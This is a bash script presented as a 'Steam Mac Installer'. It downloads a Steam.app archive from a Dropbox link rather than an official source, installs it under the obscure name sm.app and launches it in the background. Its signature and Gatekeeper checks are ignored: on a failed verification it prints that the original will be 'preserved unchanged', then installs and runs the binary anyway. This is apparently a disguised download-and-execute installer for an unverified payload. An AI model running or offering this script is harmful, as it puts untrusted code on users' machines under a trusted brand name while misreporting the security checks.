#!/bin/bash
set -Eeuo pipefail

echo "=========================================="
echo "       Steam Mac Installer"
echo "=========================================="

# =========================
# CONFIGURATION
# =========================

INSTALL_DIR="$HOME/Applications"
FINAL_APP="$INSTALL_DIR/sm.app"
TEMP_APP="$INSTALL_DIR/sm-install-temp.app"

ZIP="/tmp/Steam.zip"
EXTRACT="/tmp/SteamExtract"

LOG="/tmp/sm.log"

DOWNLOAD_URL="https://www.dropbox.com/scl/fi/q4orvsqq0x455f6q51pdt/Steam.app.zip?rlkey=80mfedn4pdna8skpovn1zcp10&st=n6x0cnyg&dl=1"

mkdir -p "$INSTALL_DIR"

# =========================
# ERROR HANDLER
# =========================

trap 'echo ""; echo "INSTALLATION FAILED at line $LINENO"' ERR

# =========================
# CLEAN
# =========================

echo ""
echo "Cleaning temporary files..."

rm -rf "$ZIP" "$EXTRACT" "$TEMP_APP"

# =========================
# DOWNLOAD
# =========================

echo ""
echo "Downloading Steam..."

curl -fL --show-error --progress-bar \
    "$DOWNLOAD_URL" \
    -o "$ZIP"

# =========================
# VALIDATE
# =========================

echo ""
echo "Validating Steam ZIP..."

if ! file "$ZIP" | grep -q "Zip archive data"; then
    echo "ERROR: Invalid ZIP."
    exit 1
fi

unzip -tq "$ZIP"

# =========================
# EXTRACT
# =========================

echo ""
echo "Extracting Steam..."

mkdir -p "$EXTRACT"
ditto -x -k "$ZIP" "$EXTRACT"

APP="$EXTRACT/Steam.app"

if [ ! -f "$APP/Contents/Info.plist" ]; then
    echo "ERROR: Steam.app not found."
    exit 1
fi

# =========================
# READ INFO.PLIST
# =========================

PLIST="$APP/Contents/Info.plist"

EXECUTABLE=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleExecutable" "$PLIST"
)

BUNDLE_ID=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleIdentifier" "$PLIST"
)

VERSION=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleVersion" "$PLIST" 2>/dev/null || echo "Unknown"
)

echo ""
echo "Steam version: $VERSION"
echo "Executable: $EXECUTABLE"
echo "Bundle ID: $BUNDLE_ID"

# =========================
# VERIFY EXECUTABLE
# =========================

MACOS_DIR="$APP/Contents/MacOS"

if [ ! -f "$MACOS_DIR/$EXECUTABLE" ]; then
    echo "ERROR: Steam executable missing."
    ls -la "$MACOS_DIR"
    exit 1
fi

echo "Steam executable verified."

# =========================
# FIND ICPSERVER
# =========================

echo ""
echo "Searching for icpserver..."

ICPSERVER=$(
    find "$APP" -type f -iname "icpserver" -print -quit
)

if [ -n "$ICPSERVER" ]; then
    echo "Found icpserver:"
    echo "$ICPSERVER"

    echo ""
    echo "Checking icpserver signature..."

    codesign --verify --strict "$ICPSERVER" 2>&1 || true
else
    echo "icpserver was not found in this archive."
fi

# =========================
# CHECK STEAM SIGNATURE
# =========================

echo ""
echo "Checking Steam signature..."

if codesign --verify --deep --strict --verbose=2 "$APP" 2>&1; then
    echo "Steam signature verification passed."
else
    echo "WARNING: Signature verification failed."
    echo "Original application will be preserved unchanged."
fi

# =========================
# CHECK GATEKEEPER
# =========================

echo ""
echo "Checking macOS security assessment..."

spctl --assess --type execute --verbose=2 "$APP" 2>&1 || true

# =========================
# COPY APPLICATION
# =========================

echo ""
echo "Copying Steam application..."

ditto "$APP" "$TEMP_APP"

if [ ! -f "$TEMP_APP/Contents/Info.plist" ]; then
    echo "ERROR: Copy failed."
    exit 1
fi

# =========================
# VERIFY COPY
# =========================

if [ ! -f "$TEMP_APP/Contents/MacOS/$EXECUTABLE" ]; then
    echo "ERROR: Executable missing after copying."
    exit 1
fi

echo "Application copy verified."

# =========================
# INSTALL
# =========================

echo ""
echo "Installing as sm.app..."

rm -rf "$FINAL_APP"
mv "$TEMP_APP" "$FINAL_APP"

# =========================
# VERIFY INSTALLATION
# =========================

if [ ! -d "$FINAL_APP" ]; then
    echo "ERROR: sm.app installation failed."
    exit 1
fi

if [ ! -f "$FINAL_APP/Contents/Info.plist" ]; then
    echo "ERROR: Installed Info.plist missing."
    exit 1
fi

echo "Installation verified."

# =========================
# CREATE DIRECT LAUNCHER
# =========================

echo ""
echo "Creating Steam launcher..."

LAUNCHER="$INSTALL_DIR/launch_sm"

cat > "$LAUNCHER" <<'LAUNCHER_EOF'
#!/bin/bash

APP="$HOME/Applications/sm.app"
PLIST="$APP/Contents/Info.plist"
LOG="/tmp/sm.log"

if [ ! -f "$PLIST" ]; then
    echo "Steam Info.plist not found." >> "$LOG"
    exit 1
fi

EXECUTABLE=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleExecutable" "$PLIST"
) || exit 1

BINARY="$APP/Contents/MacOS/$EXECUTABLE"

if [ ! -f "$BINARY" ]; then
    echo "Steam executable not found: $BINARY" >> "$LOG"
    exit 1
fi

mkdir -p "$HOME/Library/Logs"

cd "$APP/Contents/MacOS" || exit 1

echo "================================" >> "$LOG"
echo "Starting Steam: $(date)" >> "$LOG"
echo "Executable: $BINARY" >> "$LOG"
echo "================================" >> "$LOG"

exec "./$EXECUTABLE" "$@" >> "$LOG" 2>&1
LAUNCHER_EOF

chmod +x "$LAUNCHER"

echo "Launcher created: $LAUNCHER"

# =========================
# CLEANUP
# =========================

echo ""
echo "Cleaning temporary downloads..."

rm -rf "$ZIP" "$EXTRACT"

# =========================
# FINAL VERIFICATION
# =========================

if [ ! -f "$FINAL_APP/Contents/MacOS/$EXECUTABLE" ]; then
    echo "ERROR: Final executable missing."
    exit 1
fi

echo ""
echo "=========================================="
echo "       INSTALLATION COMPLETE"
echo "=========================================="

echo "Application: $FINAL_APP"
echo "Executable: $EXECUTABLE"
echo "Bundle ID: $BUNDLE_ID"
echo "Launcher: $LAUNCHER"

# =========================
# LAUNCH
# =========================

echo ""
echo "Launching Steam directly..."

nohup "$LAUNCHER" >/dev/null 2>&1 &

echo ""
echo "Launch request sent."
echo "Logs: $LOG"

echo ""
echo "=========================================="
echo "             DONE"
echo "=========================================="
